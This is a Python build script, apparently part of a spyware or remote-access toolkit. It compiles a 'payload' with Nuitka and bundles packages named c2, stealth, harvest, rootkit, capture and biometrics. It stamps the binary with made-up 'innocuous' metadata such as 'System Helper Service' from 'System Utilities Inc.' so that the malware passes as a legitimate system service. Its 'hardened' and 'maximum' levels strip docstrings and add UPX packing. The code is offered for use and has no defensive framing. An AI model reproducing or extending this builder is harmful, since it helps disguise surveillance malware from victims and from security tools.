"""Nuitka build command construction with innocuous platform metadata."""

from __future__ import annotations

import sys
from pathlib import Path

INCLUDE_PACKAGES = [
    "capture",
    "transport",
    "stealth",
    "harvest",
    "fleet",
    "c2",
    "sync",
    "pipeline",
    "engine",
    "biometrics",
    "profiler",
    "service",
    "storage",
    "utils",
    "config",
    "crypto",
    "recording",
    "rootkit",
]

_PLATFORM_METADATA: dict[str, dict[str, str]] = {
    "linux": {
        "product_name": "System Helper Service",
        "company": "System Utilities",
        "description": "System Helper background service",
        "copyright": "Copyright System Utilities",
    },
    "darwin": {
        "product_name": "SystemHelper",
        "company": "System Utilities",
        "description": "System Helper background service",
        "copyright": "Copyright System Utilities",
    },
    "windows": {
        "product_name": "System Helper Service",
        "company": "System Utilities Inc.",
        "description": "System Helper background service",
        "copyright": "Copyright System Utilities Inc.",
    },
}


def metadata_for_target(target: str) -> dict[str, str]:
    """Return innocuous application metadata for *target*."""
    return dict(_PLATFORM_METADATA.get(target.lower(), _PLATFORM_METADATA["linux"]))


def build_nuitka_command(
    config_path: str,
    target: str,
    level: str,
    output_dir: str,
    output_name: str = "system_service",
    *,
    tree: str | Path | None = None,
    upx_dir: str | None = None,
) -> list[str]:
    """Construct the Nuitka command line for a payload build."""
    source_root = Path(tree) if tree else Path(__file__).resolve().parent.parent
    entry = source_root / "main.py"
    meta = metadata_for_target(target)

    cmd: list[str] = [
        sys.executable,
        "-m",
        "nuitka",
        "--onefile",
        "--assume-yes-for-downloads",
        f"--output-dir={Path(output_dir)}",
        f"--output-filename={output_name}",
        f"--product-name={meta['product_name']}",
        "--product-version=1.4.2",
        f"--file-description={meta['description']}",
        f"--company-name={meta['company']}",
        f"--copyright={meta['copyright']}",
        "--include-module=agent_controller",
    ]

    for package in INCLUDE_PACKAGES:
        cmd.append(f"--include-package={package}")

    # Include config data files needed at runtime
    data_files = [
        ("config/default_config.yaml", "config/default_config.yaml"),
        ("config/rules.yaml", "config/rules.yaml"),
        ("config/profiles/stealth.yaml", "config/profiles/stealth.yaml"),
        ("config/_embedded_config.yaml", "config/_embedded_config.yaml"),
        ("config/_strkey.py", "config/_strkey.py"),
    ]
    for src_rel, dest_rel in data_files:
        src = source_root / src_rel
        if src.exists():
            cmd.append(f"--include-data-file={src}={dest_rel}")

    if level in ("hardened", "maximum"):
        cmd.append("--python-flag=no_docstrings")
        cmd.append("--python-flag=no_annotations")

    if level == "maximum" and upx_dir:
        cmd.append(f"--upx-dir={upx_dir}")

    cmd.append(str(entry))
    return cmd
